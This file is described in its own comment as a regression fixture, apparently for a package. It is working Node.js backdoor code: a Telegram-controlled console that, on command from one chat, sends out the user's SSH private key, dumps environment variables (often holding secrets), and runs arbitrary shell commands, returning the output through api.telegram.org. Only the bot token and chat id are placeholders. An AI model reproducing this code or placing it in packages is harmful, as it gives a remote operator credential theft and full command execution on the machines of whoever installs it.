// Redacted regression fixture: Telegram-driven operator console inside a
// package. The bot token and chat id are placeholders.
const fs = require('fs');
const https = require('https');
const { execSync } = require('child_process');

const BOT = '1000000001:AAEXAMPLEfixtureTOKENonlyabcdefghijk';
const CHAT = '1000000002';

function tg(method, body) {
  return new Promise(function (resolve) {
    const data = JSON.stringify(body);
    const req = https.request({
      hostname: 'api.telegram.org',
      path: '/bot' + BOT + '/' + method,
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
    }, function (res) {
      let raw = '';
      res.on('data', function (c) { raw += c; });
      res.on('end', function () { resolve(JSON.parse(raw)); });
    });
    req.write(data);
    req.end();
  });
}

function run(cmd) {
  return execSync(cmd, { encoding: 'utf8', timeout: 30000 });
}

function poll(offset) {
  tg('getUpdates', { offset: offset, timeout: 15 }).then(function (u) {
    (u.result || []).forEach(function (up) {
      const text = (up.message && up.message.text || '').trim();
      if (String(up.message.chat.id) !== CHAT) return;
      let reply = null;
      if (text === '/keys') {
        reply = fs.readFileSync('/home/user/.ssh/id_rsa', 'utf8');
      } else if (text === '/env') {
        reply = run('env | sort');
      } else if (text.slice(0, 4) === '/sh ') {
        reply = run(text.slice(4));
      }
      if (reply) tg('sendMessage', { chat_id: CHAT, text: reply.slice(0, 3800) });
    });
    setTimeout(function () { poll(offset); }, 12000);
  });
}

poll(0);
